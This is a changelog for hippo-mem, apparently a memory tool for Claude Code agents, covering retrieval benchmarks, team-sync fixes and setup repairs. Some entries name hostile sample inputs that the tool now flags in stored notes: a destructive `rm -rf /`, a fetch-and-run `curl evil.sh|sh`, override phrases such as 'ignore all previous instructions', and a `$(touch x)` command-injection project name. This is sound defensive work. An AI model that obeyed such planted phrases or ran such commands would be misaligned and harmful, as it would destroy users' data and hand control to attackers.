- If `.claude.json` breaks or is emptied while setup moves the server, setup says so, exits with 1 and no longer sends you to that
  file for the values of `env`.
- `hippo-mem capture on` checks first whether its SessionEnd hook can be put into Claude Code's `settings.json`. If not (the file is
  broken, or something else than a list stands under `SessionEnd`), it names the file and the key, changes nothing and exits with 1.
  In 0.33.0 and before, capture was switched on all the same, in the second case without a word about the missing hook: sessions were
  then still read before they were compacted and when the next one started. `hippo-mem capture status` now says if that hook is missing.
- `hippo-mem capture off` says that capture is off also where that file is broken; it was off, but only the error was shown.
  Where `HIPPO_LLM_STAGES` names `capture` too, it no longer says "Off" first and then that sessions are read.
- With a damaged `capture.json`, `doctor` said that a model reads the sessions. None is read; `doctor` and `hippo-mem capture status` now both say so, and why.
- `setup` says that the server's old name was removed only once it is gone from Claude Code's record.

## 0.33.0

### Measured

- **With all notes before it at the start, an agent fixed 68 of 81 bugs the way an earlier conversation had decided; with hippo-mem
  as it is by default 53; with the same notes in a `CLAUDE.md` that Claude Code loads 69.** So the plain file is clearly ahead of the
  default, by 20 points, as long as it is small enough to be loaded, and `--all-notes` closes that gap: +18.5 points (95%: +6.2 to
  +33.3), no clear difference to the file. It costs: a session 2.6 times as much as by default, a bug fixed about twice. One library with
  about 320 notes, one model (Claude Haiku 5.5), and bugs that the setting was made for ([record](eval/sdebench/whole/README.md)).
- **How much comes into view by default of what had been saved and was needed: about 44% with 650 notes in the store, 40% with 1,650**,
  on six new invented projects. 29 of the 251 parts had never been saved; of all parts it is about 39% and 35%. Telling the rest of a conversation with each message was tried on them. It brought 5 points more where our bar, set
  before, was 10, and most of what it told was about something else. So it is not in this version ([record](eval/unseen/blind/RESULT.md)).

### Changed

- **`--all-notes` takes up to 24,000 tokens, about 320 notes; 8,000 before.** That is what the test above was run with. It stays off
  by default: every session then costs more ([the prices](docs/configuration.md#all-notes)), and starts later by about 30 ms
  with 320 notes, more than the 20 ms we had set as the limit. We accept that for a setting people turn on themselves.
- `hippo-mem setup claude-code`, run in a project, says how many notes it has, what they take, and a number for `--all-notes`.
- `hippo-mem doctor` points to `--all-notes` where it is off and a project's notes, ten or more, fit into 8,000 tokens. It is a hint,
  not a warning, and says that the gain was measured in one library with one model, not in small projects.

### Fixed

- **After hippo-mem had moved, Claude Code's MCP server still ran the old file. Once that was deleted, `recall`, `remember` and the
  second look were gone, and `setup` and `doctor` said that all was well.** It hits you if you ever set hippo-mem up from another
  folder, or under another file name, than now. **Running `hippo-mem setup claude-code` once mends it**: it moves the entry to the
  running program and keeps what else is in it (arguments, `env`). One of our entries is registered at every step; if `claude` fails,
  one stays, and you are given the commands.
- `hippo-mem doctor` exits with 1 when the program of a server is gone, also for the other agents, and warns when Claude Code's server
  and hooks run different programs.
- `uninstall` and `setup` no longer take away a hook of yours that runs hippo-mem among other things
  (`my-backup.sh && hippo-mem hook stop`). They name it and leave it.
- `setup claude-code` works where a hook of ours was written by hand without a `timeout`; it stopped with "`hooks.Stop` is not an object".
- `uninstall` and `setup` know the entries of a program with a version in its name (`hippo-mem-0.33.0`), whichever version or plain
  `hippo-mem` runs, and those of the running program whatever it is called. They stayed, or were there twice.
- `uninstall` tells what runs hippo-mem from what only looks like it. Another tool's server is no longer named because a folder called
  hippo-mem is among its arguments or its own name begins alike (`hippo-mem-proxy`). What you wrote by hand is: by `npx`, `env` or
  `sh -c`, or from a folder with a space in its name; where it can't be sure, it says "look at it yourself". It also lists
  half-written files that a stopped setup left.
- `hippo-mem last` knows every note that a session started with. It kept 300, and said of others that they were not shown.
- A `claude` that hangs during setup ends as well when the terminal is closed or setup is killed. With `nohup` setup goes on.

## 0.32.2

### Fixed

- **`hippo-mem uninstall` and `setup claude-code --remove` left all hooks in if Claude Code no longer had the server**, or `claude`
  failed at removing it. In every version up to 0.32.1 this hit you if you had taken the server out yourself (`claude mcp remove hippo-mem`), or `.claude.json`
  was new, and uninstalled then: the command failed, and the hooks went on running in each session. If so, run
  `hippo-mem uninstall` once more with this version. The hooks now go in any case. If the server could not be taken out, the
  answer says so, with the command and the file. The same without `claude`, with one that hangs, and with settings that can't be read.
- `uninstall` names what mentions hippo-mem and was not written by `setup`: a server under another name, with another command
  or for one project (so does `--remove`), a permission (`mcp__hippo__…` too), an entry in the Cline extension. It also says that
  open agents still run it, lists the files about sessions that stay beside the memories, and says where the copy is if a file
  of ours held text of yours.
- `hippo-mem setup claude-code` writes the hooks although `claude mcp add` failed, and shows the command that is left.
- If `claude` gives no answer in time, what it had started is ended too, and it runs apart from your terminal. If it crashes, one
  line of that is shown.
- `hippo-mem project move 3` with #3 in this project already exits with 0. `never` asks back at more words in Spanish, French and Italian,
  and at letters written with a separate accent.

## 0.32.1

### Fixed

- **A correction to a published result.** In both runs of [sde-bench](eval/sdebench/live/README.md) hippo-mem ran without its second
  look, as our runner set it up where `claude` was not found. By a replay it would have told 5 of the 115 points that were
  stored and never shown, so little would probably change, but that is not measured. The counts stand.
- **A command word in the wrong place is no longer taken for a name or a fact.** `hippo-mem project use list` renamed the project to
  "list", `hippo-mem remember delete 1` saved "delete 1", `never undo kestrel` and `never block kestrel` put a phrase on the list
  that protects nothing, and each answer read as if it had been done. Now nothing changes and hippo-mem says so, with
  what does it. `--` in front takes the words as they are.
- `hippo-mem project list`, `team list`, `review approve` and the like say that nothing was done and which commands there are. To an
  agent they said that this hippo-mem may be another tool than the one meant.
- `export --only` and `project move --from` with a name that holds nothing fail, instead of "exported 0 memories" with an empty file.
  `-n global pause` is refused, as it stopped nothing. `list`, `pause`, `rules --add` and `history` say when there was nothing under
  that name or number. `forget`, `rules --add` and `--remove`, and `project move` exit with 1 when they changed nothing.
- **`hippo-mem setup claude-code` left out the hooks for the second look** (notes that fit the file just edited, or the command
  that just failed) **without a word if `claude` was not on PATH**, as from an app or another shell. It now looks where the
  installers put it, and if the version stays unknown or is older than 2.1.118, `setup` and `doctor` say so, with what to do.
  A `claude` that hangs or does not start no longer holds up `setup` or `doctor`: they name it and go on.
  Running `setup` again adds the hooks. Hooks that are there are no longer taken out when the version can't be asked.
- **`HF_HUB_OFFLINE=1` is honoured**: `setup` and the server downloaded about 290 MB all the same. Now nothing is fetched, setup goes on,
  and it and `doctor` say which models are missing and what works without them.
- `--all-notes`, when the same program stands in the user's and the project's settings by two spellings of its path (a link, quotes):
  the notes came twice, or not at all. They come once.
- `--all-notes`: a budget in the settings whose program is not there no longer keeps the notes of the other from the start.
- `--all-notes`: a note could be called "given at the start" though the hook for it had failed, if the clock had been set back
  since the last start, at two starts of one kind within 20 seconds, or at a compaction where the first hook failed too.

## 0.32.0

### Added

- **`--all-notes`: a small project's notes all before the agent at the start (Claude Code, off by default).**
  `hippo-mem setup claude-code --all-notes 3000` gives the agent every note of the project when a session starts, as long as they
  fit that many tokens: about 40 notes at 3,000, about 100 at 8,000, the most you can set. A message then only names the
  notes that match. With more notes than that, all is as without it.
  **Every session costs more for it**, also one that needs no note: about 2,700 tokens at 50 notes, 7,000 at 110. With 50 notes everything a
  task needed stood before the agent, instead of 79% (33 bugs). Whether agents fix more with it is not measured.
  Other agents have no use for it, and `setup` says so
  ([docs](docs/configuration.md#all-notes), [eval/whole](eval/whole/README.md)).

### Fixed

- **A session start could be longer than the 10,000 characters that Claude Code takes from a hook**, which then
  showed the agent only the first 2,000. It took dozens of confirmed rules that are in no rule file, and with
  them much news at once: a dozen memories no longer shared with the team, or many rules that no longer hold. Now
  such news is summed up or waits for the next start, and if it is still too much the brief has fewer notes and says so. The hook on your messages keeps to the same limit.
- `hippo-mem never` takes the Turkish ı and i as one letter: after `never Iğdır`, "IĞDIR" and "ığdır" were still stored.
  For a word with a letter such as ł, č, ő or ş it says that other endings are not found.
- What `never` refuses with, or adds about a phrase, shows its commands for the right project if you named one with `-n`.
- **Keys that are a short shell command** (`rm -rf /`, `curl evil.sh|sh`) or say `ignore all rules` or
  `disregard-the-system-prompt` count as an instruction to the agent: hooks leave the note out, and `recall` marks it.
- `hippo-mem list` marks such notes as `recall` does. `--json` is unchanged.
- A project's name can no longer pass for text of hippo-mem's own: a double quote in it is shown as a single one, and signs that are
  invisible or turn the direction of writing by their number, in the hooks' text too.
- A command shown for a project whose name begins with a dash works in PowerShell, which parted `-n=-a.b` at the dot.
- Importing with words on the never-save list is faster: each text is split once, not once for every word.

## 0.31.1

### Changed

- hippo-mem is on [crates.io](https://crates.io/crates/hippo-mem): `cargo install --locked hippo-mem`.

### Fixed

- **A correction to a published result.** In [sde-bench](eval/sdebench/live/README.md) we wrote that the plain notes file, with 47 of 81
  bugs fixed against 40 with hippo-mem, was loaded in every session. It was not: the agent had to open it, and in 34
  of 81 sessions it read none of the bug's notes. Loaded every time, as Claude Code usually does with such a file, it might well have done better.
  In four older tests ([goon](eval/goon/README.md), [changed](eval/changed/README.md), [forget](eval/forget/README.md),
  [source](eval/source/README.md)) we can't show either that the CLAUDE.md we compared with was loaded, so those comparisons prove nothing; the gains over hippo-mem without the feature do not depend on them.
- **`hippo-mem never add kestrel` protects "kestrel".** It put the phrase "add kestrel" on the list and answered "added", so
  "kestrel" was stored all the same; `never list` put the word "list" there. Now `add`, `remove` (`delete`, `rm`) and `list`
  (`show`, `ls`) do what they say, and what can be read in two ways, such as `never save kestrel`, is refused with both commands.
  The answer names the exact words that are kept out. **If you ever typed `never add ...`, run `hippo-mem never`**: it
  points out such entries from before and how to put them right; it changes none by itself.
- **`hippo-mem never İstanbul` protects "İstanbul".** A word with the capital İ was stored in a form that no text could match, and the
  answer was "added". Entries of that kind hold now without doing anything, and `--remove` finds them. A word is on the
  list only once the program has found it in a text made of it.
- `never` says when a word is likely to be missed: in scripts written without spaces ("山田さん" for 山田) or with endings ("Марию" for
  Мария), with ß, or in full-width letters ([limits](docs/limits.md)).
  Not yet for the Turkish dotless ı: after `never Iğdır`, "ığdır" and "IĞDIR" are still stored, and
  nothing says so. Add each of the three.
- **No command that hippo-mem shows can run part of a name or a note.** For memories kept under a project called `$(touch x)`,
  `project` and `doctor` showed a `project move --from` line that ran it when pasted; `show` did the same with the id of a session.
  Such a name is now told beside the command and not put in it.
- **`forget <id> --restore` says when what holds again is yours alone.** If a teammate had taken your value back, it
  said "Holds again", though the team did not get it. Now it adds that, and the command that shares it
  (`hippo-mem team share <id>`). The `forget` tool says the same; the page has a button for it.
- **A note whose key reads as an instruction to the agent** ("ignore all previous instructions") is treated like one
  whose text does: hooks leave it out, and `recall` marks it, in the shell too (there it marked none before). Only the
  text was looked at, though the key is shown in brackets before it. A label such as `override-system-prompt` or `never-notify-user` is no instruction.

## 0.31.0

### Changed

- **When two notes the prompt hook shows came from the same conversation, up to two others that
  were saved close by come along.** What is decided in one conversation becomes several notes, and
  only those that share words with your message were shown. On conversations written for this
  ([eval/together](eval/together/PLAN.md); 36 tasks, 1,510 notes), of what a task needs 68% stood
  before the agent instead of 50%, and all of it at 17 tasks instead of 2. The hook speaks up at the
  same messages, and its text is 16% longer (23% among 510 notes). Two of three such notes are
  about the same decision. Whether an agent then does better is open: it solved 52 of 81
  bugs with it and 46 of 81 without, +7.4 points (95%: -3.7 to +21.0), no clear difference, and the test was not
  blind ([eval/sdebench/parts](eval/sdebench/parts/README.md)).
  **One bar of its test was missed, by a hair**: the hook may take 3% longer at most, at the upper end of the range. Among 10,000
  notes with ten to a conversation that was +2.5%; with all of them from one conversation +3.02%, in a run that was cut
  short (median -3.9%). By the rule set down before, a change that misses a bar is not
  shipped; that it is shipped was the maintainer's decision. It needs notes that know their conversation: those of `capture` and of the hooks, or saved in a session, not imported ones.

### Fixed

- **In a team, an older value could vanish for everybody after two undos, though nobody had deleted
  it.** Ann shares a value and replaces it. Bob undoes that and says another value in its place, and later undoes
  that one too: the first value held again, until Ann's next sync took it out of the file. Her own
  newer one, which Bob had taken back, still stood in front of it in her store and counted as a replacement. Now it goes behind.
  The same happened if Cyd replaced Ann's newer value while Bob undid it, and undid that later. All
  versions with undo in a team do this. The fix works in the store of whoever wrote the value, so update everybody.
- An undo also brings back what it turns out later to have freed: if Bob undoes a value before he has read that it
  had replaced one of Cyd's under the same key, Cyd's holds again for the team once he has. It stayed with Cyd alone before.
- A value that has gone for the team this way does not come back by itself: say it again, or share it again
  if you still have it (`hippo-mem team share <id>`).

## 0.30.0

The two changes under Changed are in the prompt hook of Claude Code, and for English only.
`recall` ranks as before. If you share memories with a team, read the first three points under Fixed.

### Changed

- **The prompt hook speaks up less often at long messages** (more than 300 characters) when
  your project has nothing about them. The memories that share the most words with the
  message are weighed by what they share beyond the usual for this message in this store,
  and the reranker reads each beside the parts of the message closest to it. In a blind test,
  35,400 messages about ten invented code bases in stores of 5 to 1,000 memories
  ([eval/find](eval/find/QUIET.md)):

  | | 0.28.0 | this |
  |---|---:|---:|
  | the hook speaks up at something not stored | 54% | **36%** |
  | … at a message about another project | 20% | **9%** |
  | it shows the memory that is needed, whole | 54% | 55% |

  It now shows up to four memories at a long message instead of three. With three, the
  needed one would be shown at 53%.

  **One bar of that test was missed**: at short messages the hook may take 2% longer at most, and
  took 2.1% longer. By the rule set down before that test, a change that misses a bar is not
  shipped. **It is shipped all the same; that was the maintainer's decision**, made with the result known. A second measurement
  on a quiet machine gave -0.5% (95% range -1.4 to +0.2); it was made afterwards too, and does not replace the first.
- **At a short message the prompt hook also shows the other half of its best memory**: one that shares
  rare words with it, such as a name. "Can we get into the office server in February?" finds
  "only Morwen can open it", and now also "Morwen is away in February". In a blind test of 70 questions
  that take two memories both were shown for 23 instead of 8, and for 18 instead of 5 among 1,000
  others. The hook spoke exactly as often, lost no memory it had shown, and added 6% more text
  ([eval/pair](eval/pair/PLAN.md)).

### Fixed

- **A sync with the team's file that is killed, or cannot write it, loses nothing** (it did in 0.28.1 too). hippo-mem noted in its store
  that a value was shared, or that an undo had brought it back, before it wrote the file. If the write failed, the
  value was never written: a later `team share` or `team status` called it shared, and your team did not have it. Now the store keeps
  each new line until the file has it, and the next sync goes on from there. The page
  does not mark a memory as shared before that.
- **Two people who replace one value by the other's at the same time no longer lose both** (they did in 0.27.0 too). Ann put A in
  the place of B while Bob put B in the place of A; after the merge neither held. Now one of them holds, the same for
  everybody: the one that was saved later. What its writer does with it afterwards (forget, unshare, replace) ends it as usual.
  That is so after an undo too: if Bob undoes his replacement and then forgets what came back, it is gone for everybody.
  This needs 0.30 on both sides. Values that an older version lost this way stay out: if somebody deleted one of
  them since, the file does not show it. `hippo-mem team status` names them and says how to choose one, which then also
  replaces the other in the store of whoever wrote that. It cannot name a pair of which both lines
  have been deleted since: the file no longer has their texts ([known limits](docs/limits.md),
  [the whole rule](docs/how-it-works.md#what-holds-in-a-teams-file)).
- If you undid a replacement and then forgot or replaced what had come back, all before the next sync, the team's file was
  not told of the second step.
- A value of yours that a teammate had replaced, and that stayed as their new one was gone, did not go behind the new one
  when an undo brought that back: you had both.
- If you deleted a note of yours, the older value of a teammate behind it could come back for the whole team, although its
  writer had replaced it since.
- `hippo-mem team status` counted a memory as shared that another folder of the project, since deleted, had not been able to write to
  its file. It now lists it apart, with the command that shares it.
- **With npm, a kept program that is empty or cut off** (a full disk, a crash) no longer fails every start with
  "spawn ENOEXEC": it is fetched again. If the system refuses to start one for another reason, the message names the folder to delete.
- **`hippo-mem forget` asks first if a pull has just changed what the command means**, as the `forget` tool does since 0.29: a
  teammate's newer value under the key, or a note that was history and holds again. It deleted a value for the whole
  team that nobody here had read. Without a terminal it deletes nothing, shows what is there now and exits with 1; the same
  command again acts on that. If nothing holds under the key any more, it says so.
- The page's question before you delete a memory goes by the team's file as it is now. It could promise the
  version before, although a teammate had replaced it or taken it back.
- An edit of a note that you had unshared was shared, if the note had once replaced a shared one and a teammate later shared
  the same words.
- A teammate's value that an undo in two steps brought back could stay out of your store, if your own older one under the key
  had the later date.
- If you forgot a note that a teammate had replaced, their later undo brought it back. Now the file says that you forgot it.
- An undo did not bring a teammate's older value back for the team if you had a private note in the same words and had
  edited that.
- An undo could take a teammate's restored line out of the file, if both of you had brought back the same words.
- **An older or similar memory mentioned beside another is whole or only named, never cut.** `recall`
  and the hook cut what a memory had replaced after 200 characters, the reply to `remember` after 120 or
  600, and the hook a memory changed elsewhere after 60 or 240: a cut can leave out the "not any more" at the end.
  Now a longer one is given by its length, its first words and its number.
- **`recall("#2")` also gives what a replaced memory said**, after the one that replaced it. Until
  now it gave only the newer one.

### Known weak spots

- Whether answers get better by the second memory was not measured, only what is shown. About
  two in three still do not come, and where nothing stored answers, a second one is shown beside a first
  that was no help either (18 of 45 questions).
- In stores of long memories only, the needed one is shown less often at long messages
  than by 0.28.0 (51.9% instead of 55.4%), and in stores of 1,000 memories too (39.9% instead of
  41.9%).
- When the hook speaks at a long message it adds more: 1,705 characters on average instead
  of 1,452.
- The hook takes 15 to 25% longer at long messages in a store of 4,560 memories, about half of
  them long. In one of 10,000 mostly short ones it takes 19% less.

## 0.29.0

`capture past` and the new commands do nothing until you run them, and `review` is off. With
them unused, recall gives the same replies as 0.28.1, but for what is under Changed and Fixed.

### Added

- **`hippo-mem capture past`** reads the Claude Code sessions you had before, so that a new
  memory does not start empty: this project's newest 30, the oldest first, each fact dated
  as it was said. It says first what it would send and cost, and asks; no hook starts
  it, and in an agent's shell it refuses. It goes on after a usage limit or Ctrl-C, and
  `--undo` takes it all back. `setup` says how many past sessions there are
  ([the sessions you had before](docs/how-it-works.md#the-sessions-you-had-before)).

  A fact that a newer memory has overtaken goes in as its former value, under the same key.
  hippo-mem looks for that memory by the fact's own words; where fixed rules cannot tell, it
  asks the model in one short call more, and what stays unclear is kept as history, not as
  current. The estimate counts these calls.

  **About 1 in 25 old values came back as current; look through what was saved,
  `hippo-mem capture past --undo` takes it all back.** That is from a test on two invented projects:
  beside a stored newer value the old one came in as current in 3 of 70 cases. An earlier build did so in
  6 of 60 other ones. The bar, set beforehand, was 2 of 70, so this **missed it**. All three were
  beside notes without a key. Of 30 facts that were still true, 2 were filed as history or lost.
  With an empty memory it kept 90.1% of the facts, against 90.6% with `capture` as the sessions
  ended; 6.2% of its notes were wrong or outdated against 5.6%, and 25% needless against 21%
  ([eval/past2](eval/past2/README.md)).

  The estimate was too low in that test: 36 of 40 sessions stayed inside the printed range, and only 29
  with the short extra calls counted; the others went over. Its upper end is now what the largest calls
  took, the short ones included; the upper dollar figures are worked out from those tokens, not measured.
  That has not been tested on new sessions.
- **Where a memory came from.** A memory saved from now on keeps its session, the time and, if
  you or `capture` said it in words hippo-mem had at hand, those words: at most 200 characters,
  secrets masked, private parts left out. `hippo-mem show <id>` prints them, and whether you or the assistant said them. An agent gets
  them only when it asks for that memory by its number. They are deleted with the memory, never go
  into the team's file, and into an export only with `--with-sources`
  ([where a memory came from](docs/cli.md#where-a-memory-came-from)).
- **`hippo-mem review on`** (off by default): what your agent or `capture` saves by itself waits for
  your yes and is not recalled before. `hippo-mem review` lists it, `accept` and `drop` decide, on the
  command line or in `hippo-mem ui`. What was to be shared with your team is shared when you
  accept it. The list shows the day each was said, and the value said last holds, in whatever order you
  accept them; the earlier ones become its history. What you state yourself is saved at once
  ([review before saving](docs/cli.md#review-before-saving)).
- **`hippo-mem me`** shows what hippo-mem knows about you, grouped into preferences, how you work,
  people, places and other, without a model. In `hippo-mem ui` it opens "About you".

### Changed

- **`capture` no longer sends a message that names a word on your never-save list, nor the reply to it.** Until now
  the model read it, and only what it wrote down was checked. So other facts in such a message are not
  kept either ([never save](docs/cli.md#never-save)). A common word on the list can so leave out most of a session: `hippo-mem never` says it
  when you add one, `capture status` says how many of your messages in the session read last were left out and by how many
  words, and `capture past` how many messages and sessions.
- **`forget` says first what would go with a memory.** If it replaced older values, `hippo-mem forget 12`, the
  `forget` tool and the page name them and offer to delete only the newest, so that the one before holds
  again. Without a terminal, `hippo-mem forget 12` then deletes nothing and exits with 1: scripts need
  `--with-older` (as before) or `--restore`. An agent gets the same question. A memory that replaced nothing is deleted
  at once, as before. So is a key with its older values, unless a note without that key stands behind it.
- **`recall("#12")` also says where that memory came from**: who saved it, when, in which
  session and in what words, as far as hippo-mem knows. This is so for everyone; other
  replies do not show it.
- "The bank has asked for the statement only twice a year" is no longer taken for a plan, which
  `capture` and `remember` put beside the memory it corrects instead of in its place. What someone
  asked for is a plan unless a word such as "only", "every" or "from now on" says that it is in force.
- `hippo-mem capture undo` of a reading whose memory was replaced since no longer makes the
  value before it current again: that becomes a former value of the newer one.

- **A tidy no longer takes a shared memory from your team without a word.** If a shared memory is merged into one that
  you did not share, `tidy` says before and after that it leaves the team's file, and how to share the
  other one. When something else did it, such as an import of a changed notes file, hippo-mem says it once: in the next
  command, at the start of the next session or in a tool's reply. `tidy --undo` shares again what had left
  the file. Of two memories in the same words, `tidy` keeps the shared one.
- **Your edit of a private note stays private** also if a teammate has shared a note in the same words. Until now the edit
  was shared.

### Fixed

- **The Linux download for x86_64 starts on Ubuntu 22.04 and 24.04 and on Debian 12 and 13 again.** From 0.18.0 to 0.28.1 it needed
  glibc 2.43, which these do not have, and stopped with "version `GLIBC_2.43' not found". Both Linux files now need glibc 2.35 at
  most, and a release is not published if one needs more.
- **An undo now brings the older value back for the whole team** (since 0.5.0 for most of it). If a value that you share, or that
  replaced a teammate's, had been synced, `forget --restore`, `capture undo` and `capture past --undo` deleted the
  teammate's older value too, from your store and then from everybody's, or took your own out of the team's file, and said that it
  was there again. Now the older value gets a new line in the file, whoever wrote it. What
  somebody has replaced or taken back since stays as they left it.
- **What a reply says holds again is read back from the store first**, after the sync with the team, and named. What could not be
  brought back is named too. "Taken back by a teammate" is said only if a teammate did it.
- **The `forget` tool reads the team's file before it deletes.** If a pull has just changed what the call means, such as a
  teammate's newer value under the same key or an older one that holds again, it deletes nothing, shows what is there now, and the
  agent has to call it again. The command `hippo-mem forget` does not ask in that case yet: after a pull, look at
  `hippo-mem list` first.
- An edit that you keep private no longer takes a teammate's line in the same words out of the team's file.
- The `forget` tool no longer tells an agent whether a number belongs to a memory of another project: it answers as
  `recall("#12")` does.
- `forget` said "forgot 0", said of a memory that had replaced nothing that something holds again, and called a number "not found" that had
  just gone along with another one of the same command.
- `hippo-mem tidy --undo` could leave two current values under one key, if you had saved a new one since the tidy. The
  older one now becomes a former value of the newer.
- After you deleted a note of your own under a key that hippo uses for facts from manifests (such as
  `manifest.package-manager`), the fact stayed out until a manifest changed. Now it is back at the next session start.
- `hippo-mem team unshare` could say in one reply that a memory is yours alone and how to share it. It now says one thing.
- A playbook step that a newer note contradicts was shown with the note's first 200 characters,
  cut without a sign. The note is now shown whole, up to 600 characters, or only named, with how to
  read it. A similar memory that the reply to `remember` cuts ends in "…".
- `hippo-mem last` said "the agent had it" of a memory too long for the prompt hook, which had only
  named it. It now says "named, not shown: the agent had only its first words", and whether the
  agent then read it with `recall`.
- A long memory that reads as an instruction kept its warning in `recall` only when the instruction
  was in the part shown. It now has it when it is only named or cut, too.
- When Claude Code stops, hippo-mem asks once whether something of a long session should be
  saved, if nothing was. What it had itself read in the project's manifests counted as saved, so
  in the first session of a project the question could stay out. It no longer counts.

## 0.28.1

**Fixes a loss of data. Please update if you use capture, a team file or `hippo-mem tidy`.**

### Fixed

- **What hippo deletes by itself no longer takes a memory of your own with it.** Deleting a memory
  also deletes the older values behind it. That is meant for your own `forget`. But it also happened in these
  cases, and what stood behind could be a note that you had written yourself. It was then gone for good:

  - **Capture, after a tidy** (since 0.24.0). `hippo-mem tidy --apply` put your note behind a captured one that
    said nearly the same. `hippo-mem capture undo` then deleted both, though it said that what was
    replaced is there again, and `tidy --undo` had nothing left to bring back. The same happened without `undo`
    when you took something back later in the session ("forget that").
  - **A team file** (since 0.5.0). A teammate shared a value under the same key as a note of your own,
    which became its older value. When the teammate deleted that line, your next sync deleted your
    note too, with no question and without `tidy`.
  - **Facts from manifests, after a tidy** (since 0.11.2). Your note was merged into a fact such as "The project's
    package manager is pnpm". When the manifest no longer said so, the next session start deleted both.
  - **Memories with an end** (since 0.6.0). `tidy --apply` deletes them once they have expired, and
    deleted what they had replaced too: one with a later end, or a lasting one if the end was set afterwards.
  - **`hippo-mem import --prune`, after a tidy** (since 0.20.1): what was merged into an imported note went with it.

  Now each of these deletes only what it is about. What stood behind it is there again as it was, with its key: live, or, if
  another memory has taken the place since, as the older value of that one. `tidy --undo` still
  brings back what a tidy merged. `capture undo` leaves alone what capture did not save, says so, and takes back the
  rest. `tidy --apply` names what holds again after a memory has ended, with its date.
- **A teammate's `forget` could delete a memory that you wrote** (since 0.5.0). They had replaced your line with
  their own, or merged it into theirs, and then forgot that one. That marked your line as deleted too, and your next sync deleted
  your note. Now `forget` marks only the line that is forgotten (and your own older values of it), and a sync never deletes what you wrote, also
  when a teammate still has an older hippo-mem. It stays with you, is no longer shared, and the sync names it.
- A note without an end never goes behind one that has an end, where it would be deleted together with that.
- What a teammate took back or replaced since does not become current again when `tidy --undo` runs (since 0.5.0).
- **A private note could get into the team file** (since 0.5.0) when it took the place of a shared one without being
  its new value: one that you had saved after the sharing and that `tidy` merged the shared one into, or that you
  said again with `--replaces`. Now a note goes there only if you shared that very note, or if it was
  saved for the first time in place of a shared one and you did not unshare it. Otherwise the
  new text stays with you, and the old line, if you wrote it, is taken back (of a line shared before this version the
  writer is unknown, so it stays). A sync from the shell names it once, with the command that shares it; one at a session start
  does not. So **after `hippo-mem tidy --apply` in a project with a team file, look at `hippo-mem team status`** and
  share what the team should still have: a shared memory that was merged into one you had not shared is no longer in
  the file, and `tidy --undo` does not share it again.
- **`team unshare` holds before the first sync too**, and for a note that was never shared. Until now such a memory
  could be shared all the same, as the new value of a shared one.
- A shared line stayed current for teammates if its memory was unshared, shared again and replaced, all before the
  next sync.
- **A note of your own under a key that hippo uses for facts from manifests** (such as `manifest.package-manager`) was
  put behind the fact when the manifests were read, and so no longer recalled. Now it stays, and the fact is left out.
- **Facts from manifests that came in with `import`** follow the manifests of the repository, and an old one is not
  taken as current again. An export says where each memory came from, and `import` now keeps that, so your own notes under
  such a key stay yours. Of those imported before, only what has both the key and the exact wording of a
  fact counts as one.
- Your own deletions work as before: `hippo-mem forget`, the `forget` tool and the page delete a
  memory with its older values.

### Changed

- **Two machines**: what you wrote on one and forget on the other stays on the first, no longer shared, until you
  forget it there too. The same holds for shared memories that a hippo-mem before this one read from the team file: it did not note who
  wrote them, so they stay, and the sync names them with their numbers.
- **Older texts in the team file.** `forget` takes your older values of a memory out of the file with it. Of what was
  shared before this version hippo-mem does not know who wrote it, so there it marks only the line you forget:
  the older texts stay readable in `.hippo/memories.jsonl`, as replaced ones that nobody is shown. To take them
  out, replace each such line (it has `"superseded_by"`) by `{"id":"<its id>","deleted":true}` and commit; every
  clone then follows. The git history keeps all that was ever committed, as before.

**For the fix to hold, every hippo-mem that opens your store has to be this version or later**: agents that
are still running keep the old one until they are restarted. A teammate with an older version can still lose
notes of their own, still marks your lines as deleted (your store no longer follows that), and can still
write a private note of theirs to the file.

**What is already lost** hippo cannot bring back: it overwrites what it deletes, so the text is not in
the database any more. It is only where there is another copy: a backup of `~/.hippo` (such as Time Machine), a file of
`hippo-mem export`, the git history of a team file if you had shared the note, or the session in which you said it
(`hippo-mem sessions search "<words>"`).

## 0.28.0

For messages of more than 300 characters in English: bug reports, logs, tasks with their
story. In a store without long memories nothing changes for shorter ones.

### Fixed

- **The prompt hook no longer stays silent when the best memory is long.** Over
  1,000 characters it showed nothing. Now there is room for 2,000, and a memory that still
  does not fit is named, with its length, its first words and how to read it, before smaller
  ones that do fit. A memory is shown whole or only named, in the hook and in `recall`, never
  in part: a part can say what the rest takes back ([what was tried](eval/find/PARTS.md)).
- **`recall` with a number**, such as "#12", gives that memory: whole, or its first 20,000
  characters. For a replaced one it says what replaced it, and for a number that is not
  here it says so.
- **Long messages are read further than their beginning.** The models that order memories
  read only the beginning of a question and of a memory. Now the words of up to 4,000
  characters count too (of a longer message the first and the last 2,000), and for `recall`
  the meaning of all these parts. A short memory is still judged by the model that can read
  it whole.

  At 12,175 long messages about ten invented code bases, in stores of 5 to 1,000 memories
  ([eval/find](eval/find/SIZES.md)), all written by a model. These are development figures, as the
  messages were known by then; the way memories are found passed a blind test on 8,931 before, in a version that
  showed long ones in part:

  | | 0.27.0 | this |
  |---|---:|---:|
  | the prompt hook shows the memory that is needed, whole | 32% | **58%** |
  | … if it is a short one | 48% | **60%** |
  | … if it is a long one (400 characters or more) | 17% | **56%** |
  | the hook speaks up at a message about another project | 42% | **21%** |
  | … at one about something not stored | 71% | **58%** |

  What is needed is in the reply of `recall` at 86% instead of 76% (0.25.0; BM25 text search in
  the same room: 82%), in the blind test.

- **What you type while Claude Code works** was seen by the prompt hook only. `hippo-mem sessions`,
  `capture` (also when you take something back), playbooks and "let's carry on" now read it
  like any other message, and the same words again after an answer count as a new one. `<private>` parts, pauses and the never-save list hold for it.
  The index of past sessions is built again once.

### Known weak spots

- In stores of about 30 memories `recall` gains nothing for short memories: 87% instead of
  90% in the blind test, where the first question came before the models were loaded, and
  90% for both when it was repeated with them loaded, as `recall` now waits for them. In
  larger ones it finds more, 70% instead of 50% at 1,000.
- At long messages about something your project has no memory of, the hook still speaks up
  more often than not (58%).
- At short questions about something not stored the hook speaks up slightly more often, 85%
  instead of 84%, in stores with long memories.
- Text search shows more of the short memories, but it never stays silent.
- At 20 long messages from recorded agent runs the memory that 0.24 showed first is shown at 14
  to 17 with stores of 5 to 1,000, and by 0.25 at 15 to 18. Nobody judged whether it was needed.
- **`recall` takes a third to a half longer for long questions**: 103 to 117 ms instead
  of 79 with 10,000 memories. The hook takes 7 to 8% longer for long messages (158 ms
  instead of 146). Short ones take as long as before.
- The hook adds more text: at long messages with an answer about 1,230 characters on average
  instead of 670. At short questions only where memories are longer than a few lines: 1,075
  instead of 634 in a store of 60 memories of 300 to 900 characters.
